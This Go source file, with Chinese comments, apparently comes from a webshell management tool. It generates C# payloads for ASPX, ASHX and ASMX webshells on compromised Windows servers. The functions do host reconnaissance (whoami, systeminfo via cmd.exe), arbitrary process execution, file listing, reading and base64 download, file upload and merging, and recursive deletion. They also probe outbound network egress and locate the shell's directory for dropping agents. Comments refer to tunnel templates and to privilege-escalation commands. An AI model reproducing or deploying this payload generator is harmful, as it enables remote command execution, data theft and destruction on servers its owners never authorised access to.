// Package csgen 生成 ASPX / ASHX / ASMX 的 C# 源码 payload，对等 Java
// service/generator/{Aspx,Ashx,Asmx}CodeGen.java。
//
// 为什么原样搬模板：ASPX/ASHX/ASMX 的隧道模板（ECDH/MAGIC）会在服务端对这段源码
// 做**逐字节字符串替换**（例如 ECDH 的 `s.Replace("public static void run(HttpResponse r)",
// "public static string run()")`、`s.Replace("r.Write(", "__o.Write(")`、以及按 `\n  }\n}` 找结尾）。
// 因此这里的 HEADER/FOOTER/缩进/换行必须与 Java 完全一致，改一个空格都会让隧道模板改写失败。
//
// 两种方言（ByteMap 见下）：
//   - DialectResponse：`public static void run(HttpResponse r)` —— ASPX CodeGen 原始形态，
//     ASPX 专用（隧道模板会把它改写成 `run()`）；
//   - DialectContext ：`public static void Run(HttpContext ctx)` —— ASHX/ASMX 形态
//     （Java 的 a.ashx/a.asmx 与 a.aspx 生成模板都按 `Run(HttpContext)` 反射调用）。
package csgen

import "strings"

// Dialect 是 C# 源码方言。
type Dialect int

const (
	// DialectResponse：ASPX CodeGen 原始形态（run(HttpResponse)），隧道模板依赖它做字符串改写。
	DialectResponse Dialect = iota
	// DialectContext：ASHX/ASMX/普通 ASPX 形态（Run(HttpContext)）。
	DialectContext
)

const headerResponse = "using System;\n" +
	"using System.IO;\n" +
	"using System.Text;\n" +
	"using System.Web;\n" +
	"using System.Collections.Generic;\n" +
	"public class R {\n" +
	"  public static void run(HttpResponse r) {\n"

const headerContext = "using System;\n" +
	"using System.IO;\n" +
	"using System.Text;\n" +
	"using System.Web;\n" +
	"using System.Collections.Generic;\n" +
	"public class R {\n" +
	"  public static void Run(HttpContext ctx) {\n"

const footer = "  }\n}"

// writer 按方言产出"写响应"和"取别名"两种片段。
type writer struct{ d Dialect }

// RW 产出一句写响应的 C# 语句（含缩进与换行）。
func (w writer) RW(expr string) string {
	if w.d == DialectContext {
		return "    ctx.Response.Write(" + expr + ");\n"
	}
	return "    r.Write(" + expr + ");\n"
}

// RWr 产出使用局部别名 r 的写响应语句（Context 方言下必须先 VarR）。
func (w writer) RWr(expr string) string { return "    r.Write(" + expr + ");\n" }

// VarR 是 Context 方言里"把 ctx.Response 取成局部 r"的一行；Response 方言下为空。
func (w writer) VarR() string {
	if w.d == DialectContext {
		return "    var r = ctx.Response;\n"
	}
	return ""
}

// Wrap 组装完整源码（HEADER + body + "\n" + FOOTER，与 Java wrap() 一字不差）。
func Wrap(dialect Dialect, body string) string {
	if dialect == DialectContext {
		return headerContext + body + "\n" + footer
	}
	return headerResponse + body + "\n" + footer
}

// CSString 把文本转成 C# 逐字字符串字面量（@"..." + "" 转义），与 Java csString 一致。
func CSString(s string) string {
	var sb strings.Builder
	sb.Grow(len(s) + 4)
	sb.WriteString("@\"")
	for i := 0; i < len(s); i++ {
		if s[i] == '"' {
			sb.WriteString(`""`)
		} else {
			sb.WriteByte(s[i])
		}
	}
	sb.WriteByte('"')
	return sb.String()
}

// ---- whoami / hostname / sysinfo ----

// Whoami 输出 "域\\用户"（Java AspxCodeGen.whoami / AshxCodeGen.whoami）。
func Whoami(d Dialect) string {
	w := writer{d}
	return Wrap(d, w.VarR()+
		w.RWr(`Environment.UserDomainName`)+
		w.RWr(`"\\"`)+
		w.RWr(`Environment.UserName`))
}

// Hostname 输出机器名。
func Hostname(d Dialect) string {
	w := writer{d}
	return Wrap(d, w.RW(`Environment.MachineName`))
}

// Sysinfo 输出多行 KV（ASHX/ASMX 多一行 AppPath）。
func Sysinfo(d Dialect) string {
	w := writer{d}
	writes := func(expr string) string {
		if w.d == DialectContext {
			return w.RWr(expr)
		}
		return w.RW(expr)
	}
	body := w.VarR()
	body += writes(`"===SYSINFO_START===\n"`)
	body += writes(`"OS=" + Environment.OSVersion + "\n"`)
	body += writes(`"Arch=" + (Environment.Is64BitOperatingSystem ? "x64" : "x86") + "\n"`)
	body += writes(`"Host=" + Environment.MachineName + "\n"`)
	body += writes(`"User=" + Environment.UserDomainName + "\\" + Environment.UserName + "\n"`)
	body += writes(`"Cwd=" + Environment.CurrentDirectory + "\n"`)
	body += writes(`"Cores=" + Environment.ProcessorCount + "\n"`)
	body += writes(`"SysDir=" + Environment.SystemDirectory + "\n"`)
	body += writes(`"Temp=" + Path.GetTempPath() + "\n"`)
	if d == DialectContext {
		body += `    r.Write("AppPath=" + ctx.Request.PhysicalApplicationPath + "\n");` + "\n"
	}
	body += writes(`"===SYSINFO_END===\n"`)
	return Wrap(d, body)
}

// SysinfoFull 输出完整 systeminfo 命令原文（Windows 目标；对齐 Java AspxCodeGen.systeminfoFull）。
// body 使用局部别名 r，因此 Response/Context 两种方言都适用。
func SysinfoFull(d Dialect) string {
	w := writer{d}
	body := w.VarR() +
		w.RWr(`"===SYSINFO_START===\n"`) +
		"    try {\n" +
		"        var psi = new System.Diagnostics.ProcessStartInfo(\"cmd.exe\", \"/c systeminfo\") {\n" +
		"            UseShellExecute = false,\n" +
		"            RedirectStandardOutput = true,\n" +
		"            RedirectStandardError = true,\n" +
		"            CreateNoWindow = true\n" +
		"        };\n" +
		"        using (var p = System.Diagnostics.Process.Start(psi)) {\n" +
		"            var soSb = new StringBuilder();\n" +
		"            var seSb = new StringBuilder();\n" +
		csReadThread("            ", "soSb", "soThread", "p.StandardOutput") +
		csReadThread("            ", "seSb", "seThread", "p.StandardError") +
		"            soThread.Start(); seThread.Start();\n" +
		"            if (!p.WaitForExit(30000)) { try { p.Kill(); } catch {} r.Write(\"\\n[TIMEOUT: killed after 30s]\\n\"); }\n" +
		"            p.WaitForExit();\n" +
		"            soThread.Join(2000); seThread.Join(2000);\n" +
		"            string soResult; lock (soSb) soResult = soSb.ToString();\n" +
		"            string seResult; lock (seSb) seResult = seSb.ToString();\n" +
		"            r.Write(soResult);\n" +
		"            if (!string.IsNullOrEmpty(seResult)) r.Write(\"\\n[STDERR]\\n\" + seResult);\n" +
		"        }\n" +
		"    } catch (Exception ex) { r.Write(\"ERR:\" + ex.Message); }\n" +
		w.RWr(`"\n===SYSINFO_END===\n"`)
	return Wrap(d, body)
}

// ---- 文件操作（Stage 4 会用，这里一并固化，避免以后再动模板） ----

// Ls 列目录：d<tab>lastmod<tab>name / f<tab>size<tab>lastmod<tab>name。
func Ls(d Dialect, path string) string {
	w := writer{d}
	if path == "" {
		path = "."
	}
	p := CSString(path)
	body := w.VarR() +
		"    var di = new DirectoryInfo(" + p + ");\n" +
		"    if (!di.Exists) { r.Write(\"ERR_NO_DIR:\" + di.FullName); return; }\n" +
		"    var sb = new StringBuilder();\n" +
		"    foreach (var dd in di.GetDirectories()) {\n" +
		"        sb.Append(\"d\\t\").Append(dd.LastWriteTime.ToString(\"yyyy-MM-dd HH:mm:ss\")).Append(\"\\t\").Append(dd.Name).Append(\"\\n\");\n" +
		"    }\n" +
		"    foreach (var ff in di.GetFiles()) {\n" +
		"        sb.Append(\"f\\t\").Append(ff.Length).Append(\"\\t\").Append(ff.LastWriteTime.ToString(\"yyyy-MM-dd HH:mm:ss\")).Append(\"\\t\").Append(ff.Name).Append(\"\\n\");\n" +
		"    }\n" +
		w.RWr("sb.ToString()")
	return Wrap(d, body)
}

// Cat 读文件（Encoding.Default）。
func Cat(d Dialect, path string) string {
	w := writer{d}
	p := CSString(path)
	body := "    if (!File.Exists(" + p + ")) { " + strings.TrimSpace(w.RW(`"ERR_NO_FILE:" + `+p)) + " return; }\n" +
		w.RW("File.ReadAllText("+p+", Encoding.Default)")
	return Wrap(d, body)
}

// ReadBase64 读整个文件并 base64（下载用）。
func ReadBase64(d Dialect, path string) string {
	w := writer{d}
	p := CSString(path)
	body := "    if (!File.Exists(" + p + ")) { " + strings.TrimSpace(w.RW(`"ERR_NO_FILE:" + `+p)) + " return; }\n" +
		w.RW("Convert.ToBase64String(File.ReadAllBytes("+p+"))")
	return Wrap(d, body)
}

// ReadBase64Partial 读前 N 字节并 base64（分块下载）。
func ReadBase64Partial(d Dialect, path string, maxBytes int) string {
	w := writer{d}
	p := CSString(path)
	body := "    if (!File.Exists(" + p + ")) { " + strings.TrimSpace(w.RW(`"ERR_NO_FILE:" + `+p)) + " return; }\n" +
		"    var fs = new FileStream(" + p + ", FileMode.Open, FileAccess.Read, FileShare.ReadWrite);\n" +
		"    try {\n" +
		"        int n = (int)Math.Min((long)" + itoa(maxBytes) + ", fs.Length);\n" +
		"        var buf = new byte[n];\n" +
		"        int read = fs.Read(buf, 0, n);\n" +
		w.RW("Convert.ToBase64String(buf, 0, read)") +
		"    } finally { fs.Close(); }\n"
	return Wrap(d, body)
}

// ReadBase64PartialWithSize 在 Partial 基础上同包回传文件总大小：
// 首行输出 fs.Length（文件不存在时输出 -1），第二行起为 base64 数据。
// 调用方据此省掉单独的 FileSize 请求（HEX 预览 2 包变 1 包）。
func ReadBase64PartialWithSize(d Dialect, path string, maxBytes int) string {
	w := writer{d}
	p := CSString(path)
	body := "    if (!File.Exists(" + p + ")) { " + strings.TrimSpace(w.RW(`"-1\n"`)) + " return; }\n" +
		"    var fs = new FileStream(" + p + ", FileMode.Open, FileAccess.Read, FileShare.ReadWrite);\n" +
		"    try {\n" +
		"        int n = (int)Math.Min((long)" + itoa(maxBytes) + ", fs.Length);\n" +
		"        var buf = new byte[n];\n" +
		"        int read = fs.Read(buf, 0, n);\n" +
		w.RW(`fs.Length + "\n" + Convert.ToBase64String(buf, 0, read)`) +
		"    } finally { fs.Close(); }\n"
	return Wrap(d, body)
}

// ReadBase64Tail 读文件末尾最多 maxBytes 字节并 base64（实时输出用）。
// 用 FileShare.ReadWrite 打开，尽量允许读取仍被后台进程写入的日志文件。
func ReadBase64Tail(d Dialect, path string, maxBytes int) string {
	w := writer{d}
	p := CSString(path)
	body := "    if (!File.Exists(" + p + ")) { " + strings.TrimSpace(w.RW(`"ERR_NO_FILE:" + `+p)) + " return; }\n" +
		"    var fs = new FileStream(" + p + ", FileMode.Open, FileAccess.Read, FileShare.ReadWrite);\n" +
		"    try {\n" +
		"        long len = fs.Length;\n" +
		"        long start = len > (long)" + itoa(maxBytes) + " ? len - (long)" + itoa(maxBytes) + " : 0L;\n" +
		"        int n = (int)(len - start);\n" +
		"        fs.Seek(start, SeekOrigin.Begin);\n" +
		"        var buf = new byte[n];\n" +
		"        int read = fs.Read(buf, 0, n);\n" +
		w.RW("Convert.ToBase64String(buf, 0, read)") +
		"    } finally { fs.Close(); }\n"
	return Wrap(d, body)
}

// Stat：f<tab>lastmod<tab>size / d<tab>lastmod<tab>-1 / -1。
func Stat(d Dialect, path string) string {
	w := writer{d}
	p := CSString(path)
	body := w.VarR() +
		"    if (Directory.Exists(" + p + ")) {\n" +
		"        var di = new DirectoryInfo(" + p + ");\n" +
		w.RWr(`"d\t" + di.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss") + "\t-1"`) +
		"    } else if (File.Exists(" + p + ")) {\n" +
		"        var fi = new FileInfo(" + p + ");\n" +
		w.RWr(`"f\t" + fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss") + "\t" + fi.Length`) +
		"    } else {\n" +
		w.RWr(`"-1"`) +
		"    }\n"
	return Wrap(d, body)
}

// WriteBase64 写文件（base64 内容），输出 OK<tab>size / ERR:msg。
func WriteBase64(d Dialect, path, base64Content string) string {
	w := writer{d}
	p := CSString(path)
	body := CSString(base64Content)
	return Wrap(d, "    try {\n"+
		"        var dir = Path.GetDirectoryName("+p+");\n"+
		"        if (!string.IsNullOrEmpty(dir) && !Directory.Exists(dir)) Directory.CreateDirectory(dir);\n"+
		"        var data = Convert.FromBase64String("+body+");\n"+
		"        File.WriteAllBytes("+p+", data);\n"+
		w.RW(`"OK\t" + data.Length`)+
		"    } catch (Exception ex) { "+strings.TrimSpace(w.RW(`"ERR:" + ex.Message`))+" }\n")
}

// AppendBase64 追加写文件（base64 内容），输出 OK<tab>size / ERR:msg。
func AppendBase64(d Dialect, path, base64Content string) string {
	w := writer{d}
	p := CSString(path)
	body := CSString(base64Content)
	return Wrap(d, "    try {\n"+
		"        var dir = Path.GetDirectoryName("+p+");\n"+
		"        if (!string.IsNullOrEmpty(dir) && !Directory.Exists(dir)) Directory.CreateDirectory(dir);\n"+
		"        var data = Convert.FromBase64String("+body+");\n"+
		"        using (var fs = new FileStream("+p+", FileMode.Append, FileAccess.Write)) { fs.Write(data, 0, data.Length); }\n"+
		w.RW(`"OK\t" + new FileInfo(`+p+`).Length`)+
		"    } catch (Exception ex) { "+strings.TrimSpace(w.RW(`"ERR:" + ex.Message`))+" }\n")
}

// MergeParts 按顺序把 parts 流式追加复制到 path（覆盖写），随后删除部件，
// 输出 OK<tab>最终大小 / ERR:msg。U1 并行上传的合并步骤（源码很小，编译开销可忽略）。
func MergeParts(d Dialect, path string, parts []string) string {
	w := writer{d}
	var arr strings.Builder
	arr.WriteString("new string[] { ")
	for i, p := range parts {
		if i > 0 {
			arr.WriteString(", ")
		}
		arr.WriteString(CSString(p))
	}
	arr.WriteString(" }")
	fp := CSString(path)
	body := "    try {\n" +
		"        var dir = Path.GetDirectoryName(" + fp + ");\n" +
		"        if (!string.IsNullOrEmpty(dir) && !Directory.Exists(dir)) Directory.CreateDirectory(dir);\n" +
		"        using (var fs = new FileStream(" + fp + ", FileMode.Create, FileAccess.Write)) {\n" +
		"            foreach (var part in " + arr.String() + ") {\n" +
		"                if (!File.Exists(part)) { " + strings.TrimSpace(w.RW(`"ERR_MISSING:" + part`)) + " return; }\n" +
		"                // 壳端上传流保持打开（FileShare.ReadWrite|Delete），这里必须用同样的共享模式读。\n" +
		"                using (var pf = new FileStream(part, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete)) pf.CopyTo(fs);\n" +
		"            }\n" +
		"        }\n" +
		"        foreach (var part in " + arr.String() + ") { try { File.Delete(part); } catch {} }\n" +
		w.RW(`"OK\t" + new FileInfo(`+fp+`).Length`) +
		"    } catch (Exception ex) { " + strings.TrimSpace(w.RW(`"ERR:" + ex.Message`)) + " }\n"
	return Wrap(d, body)
}

// Mkdir 建目录（含父目录），输出 OK / ERR:msg。
func Mkdir(d Dialect, path string) string {
	w := writer{d}
	p := CSString(path)
	return Wrap(d, "    try { Directory.CreateDirectory("+p+"); "+strings.TrimSpace(w.RW(`"OK"`))+" }\n"+
		"    catch (Exception ex) { "+strings.TrimSpace(w.RW(`"ERR:" + ex.Message`))+" }\n")
}

// Rm 删除文件/目录（递归），输出 OK / ERR_NO_EXIST / ERR:msg。
func Rm(d Dialect, path string) string {
	w := writer{d}
	p := CSString(path)
	body := "    try {\n" +
		"        if (Directory.Exists(" + p + ")) Directory.Delete(" + p + ", true);\n" +
		"        else if (File.Exists(" + p + ")) File.Delete(" + p + ");\n" +
		"        else { " + strings.TrimSpace(w.RW(`"ERR_NO_EXIST:" + `+p)) + " return; }\n" +
		w.RW(`"OK"`) +
		"    } catch (Exception ex) { " + strings.TrimSpace(w.RW(`"ERR:" + ex.Message`)) + " }\n"
	return Wrap(d, body)
}

// Drives 列固定盘符（每行一个，形如 "C:\"）。
func Drives(d Dialect) string {
	w := writer{d}
	body := "    try {\n" +
		"        var sb = new StringBuilder();\n" +
		"        foreach (var dv in DriveInfo.GetDrives()) {\n" +
		"            if (dv.DriveType == DriveType.Fixed) {\n" +
		"                sb.Append(dv.Name).Append(\"\\n\");\n" +
		"            }\n" +
		"        }\n" +
		w.RW("sb.ToString()") +
		"    } catch (Exception ex) { " + strings.TrimSpace(w.RW(`"ERR:" + ex.Message`)) + " }\n"
	return Wrap(d, body)
}

// csReadThread 生成"后台线程增量读 stream 到 StringBuilder"的片段。
// 不能用 ReadToEnd + 结果变量：`start /b`/GUI 子进程会继承 stdout 句柄，
// 进程退出后管道仍不 EOF，ReadToEnd 永不返回，Join 超时后结果被整体丢弃
// （实测 calc / 提权 start 命令 4s 后返回空输出，误报"启动失败"）。
// 边读边攒，Join 超时也能拿到已经输出的部分（如 echo STARTED）。
func csReadThread(indent, sbName, readerVar, streamExpr string) string {
	return indent + "var " + readerVar + " = new System.Threading.Thread(() => {\n" +
		indent + "    try { char[] buf = new char[8192]; int n; while ((n = " + streamExpr + ".Read(buf, 0, buf.Length)) > 0) lock (" + sbName + ") " + sbName + ".Append(buf, 0, n); } catch {}\n" +
		indent + "});\n" +
		indent + readerVar + ".IsBackground = true;\n"
}

// Exec 通用 .exe 调用（ProcessStartInfo，不走 cmd；10s 超时后 Kill）。
// ASPX 方言在超时分支多一句 r.Flush()（Java AspxCodeGen.exec 有、AshxCodeGen 无）。
func Exec(d Dialect, exe, args string) string {
	w := writer{d}
	e := CSString(exe)
	a := CSString(args)
	flush := ""
	if d == DialectResponse {
		flush = "                r.Flush();\n"
	}
	body := "    try {\n" +
		"        var psi = new System.Diagnostics.ProcessStartInfo(" + e + ", " + a + ") {\n" +
		"            UseShellExecute = false,\n" +
		"            RedirectStandardOutput = true,\n" +
		"            RedirectStandardError = true,\n" +
		"            RedirectStandardInput = true,\n" +
		"            CreateNoWindow = true\n" +
		"        };\n" +
		"        using (var p = System.Diagnostics.Process.Start(psi)) {\n" +
		"            p.StandardInput.Close();\n" +
		"            var soSb = new StringBuilder();\n" +
		"            var seSb = new StringBuilder();\n" +
		csReadThread("            ", "soSb", "soThread", "p.StandardOutput") +
		csReadThread("            ", "seSb", "seThread", "p.StandardError") +
		"            soThread.Start();\n" +
		"            seThread.Start();\n" +
		"            if (!p.WaitForExit(10000)) {\n" +
		"                try { p.Kill(); } catch {}\n" +
		w.RW(`"TIMEOUT: killed after 10s\n"`) +
		flush +
		"                return;\n" +
		"            }\n" +
		"            p.WaitForExit();\n" +
		"            soThread.Join(2000);\n" +
		"            seThread.Join(2000);\n" +
		"            string soResult; lock (soSb) soResult = soSb.ToString();\n" +
		"            string seResult; lock (seSb) seResult = seSb.ToString();\n" +
		w.RW("soResult") +
		w.RW("seResult") +
		"        }\n" +
		"    } catch (Exception ex) { " + strings.TrimSpace(w.RW(`"ERR:" + ex.Message`)) + " }\n"
	return Wrap(d, body)
}

// TestOK 探活输出 ASPARTAME_TEST_OK|OS|MachineName|Domain\User|.NET-Version。
func TestOK(d Dialect) string {
	w := writer{d}
	expr := `"ASPARTAME_TEST_OK|" + Environment.OSVersion + "|" + Environment.MachineName + "|" + Environment.UserDomainName + "\\" + Environment.UserName + "|" + Environment.Version`
	return Wrap(d, w.RW(expr))
}

// Egress 生成出网探测源码：一次请求内探测全部目标（不依赖 ping/curl 命令）。
//   - 连通性：.NET TcpClient 直连 80/443（只 connect，不发 HTTP 请求），失败再用 Ping（ICMP）兜底；
//   - DNS：Dns.GetHostAddresses（系统解析器）。
//
// 输出协议见 sysinfo 的 egress 解析器：
//
//	C|<caps>\n
//	P|<target>|<kind>|<0/1>|<method>|<ip>|<detail>\n
//	D|<target>|<kind>|<0/1>|<method>|<detail>\n
func Egress(d Dialect, pingTargets, dnsTargets []string) string {
	w := writer{d}
	body := w.VarR()
	body += w.RWr(`"===EGRESS_START===\n"`)
	body += w.RWr(`"C|dotnet-tcp,dns,icmp\n"`)
	body += "    foreach (string __t in new string[] { " + csStringArray(pingTargets) + " }) {\n" +
		"        System.Net.IPAddress __ipa;\n" +
		"        bool __isIp = System.Net.IPAddress.TryParse(__t, out __ipa);\n" +
		"        string __ip = \"\";\n" +
		"        string __dt = \"\";\n" +
		"        bool __ok = false;\n" +
		"        string __m = \"\";\n" +
		"        try { var __addrs = System.Net.Dns.GetHostAddresses(__t); if (__addrs.Length > 0) __ip = __addrs[0].ToString(); } catch {}\n" +
		"        if (!__isIp) __dt = __ip != \"\" ? \"DNS \" + __ip : \"DNS 失败\";\n" +
		"        foreach (int __p in new int[] { 80, 443 }) {\n" +
		"            if (__ok) break;\n" +
		"            try {\n" +
		"                var __c = new System.Net.Sockets.TcpClient();\n" +
		"                var __ar = __c.BeginConnect(__t, __p, null, null);\n" +
		"                if (__ar.AsyncWaitHandle.WaitOne(1500)) { __c.EndConnect(__ar); __ok = true; __m = \"tcp\" + __p; }\n" +
		"                __c.Close();\n" +
		"            } catch {}\n" +
		"        }\n" +
		"        if (!__ok) {\n" +
		"            try {\n" +
		"                var __ping = new System.Net.NetworkInformation.Ping();\n" +
		"                var __pr = __ping.Send(__t, 1500);\n" +
		"                if (__pr.Status == System.Net.NetworkInformation.IPStatus.Success) { __ok = true; __m = \"icmp\"; }\n" +
		"                else if (__dt == \"\") __dt = \"icmp \" + __pr.Status;\n" +
		"            } catch {}\n" +
		"        }\n" +
		w.RWr(`"P|" + __t + "|" + (__isIp ? "ip" : "domain") + "|" + (__ok ? "1" : "0") + "|" + __m + "|" + __ip + "|" + __dt + "\n"`) +
		"    }\n"
	body += "    foreach (string __d in new string[] { " + csStringArray(dnsTargets) + " }) {\n" +
		"        System.Net.IPAddress __ipa2;\n" +
		"        bool __isIp2 = System.Net.IPAddress.TryParse(__d, out __ipa2);\n" +
		"        bool __ok2 = false;\n" +
		"        string __ip2 = \"\";\n" +
		"        string __dt2 = \"\";\n" +
		"        if (__isIp2) { __ok2 = true; __ip2 = __d; __dt2 = \"IP 地址无需解析\"; }\n" +
		"        else {\n" +
		"            try { var __a2 = System.Net.Dns.GetHostAddresses(__d); if (__a2.Length > 0) { __ip2 = __a2[0].ToString(); __ok2 = true; } } catch (Exception __e2) { __dt2 = __e2.Message; }\n" +
		"        }\n" +
		w.RWr(`"D|" + __d + "|" + (__isIp2 ? "ip" : "domain") + "|" + (__ok2 ? "1" : "0") + "|dotnet-dns|" + __ip2 + " " + __dt2 + "\n"`) +
		"    }\n"
	body += w.RWr(`"===EGRESS_END===\n"`)
	return Wrap(d, body)
}

// csStringArray 生成 "a", "b" 形式的 C# 字符串字面量列表（不含外层 {}）。
func csStringArray(list []string) string {
	var sb strings.Builder
	for i, s := range list {
		if i > 0 {
			sb.WriteString(", ")
		}
		sb.WriteString(CSString(s))
	}
	return sb.String()
}

// PhysicalAppPath：ASP.NET 物理根目录（ASPX 方言用 HttpContext.Current）。
// PhysicalAppPath 输出 shell 文件自身所在目录，与 PHP getcwd / ASP MapPath(".") /
// JSP servletPath 父目录口径一致。早先取 PhysicalApplicationPath（应用/站点根），
// shell 部署在子目录（如 /aspartame/ecdh.aspx）时会多退一级：上传的 agent/文件
// 落到父目录，而按 shell URL 同目录访问会 404。取不到自身路径时回退到应用根。
func PhysicalAppPath(d Dialect) string {
	w := writer{d}
	self := "ctx.Request.PhysicalPath"
	fallback := "ctx.Request.PhysicalApplicationPath"
	if d == DialectResponse {
		self = "HttpContext.Current.Request.PhysicalPath"
		fallback = "HttpContext.Current.Request.PhysicalApplicationPath"
	}
	body := "    try {\n" +
		"        string _d = System.IO.Path.GetDirectoryName(" + self + ");\n" +
		"        if (string.IsNullOrEmpty(_d)) _d = " + fallback + ";\n" +
		w.RW("_d") +
		"    } catch (Exception ex) { " + strings.TrimSpace(w.RW(`"ERR:" + ex.Message`)) + " }\n"
	return Wrap(d, body)
}

// ---- helpers ----

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	neg := n < 0
	if neg {
		n = -n
	}
	var buf [20]byte
	i := len(buf)
	for n > 0 {
		i--
		buf[i] = byte('0' + n%10)
		n /= 10
	}
	if neg {
		i--
		buf[i] = '-'
	}
	return string(buf[i:])
}
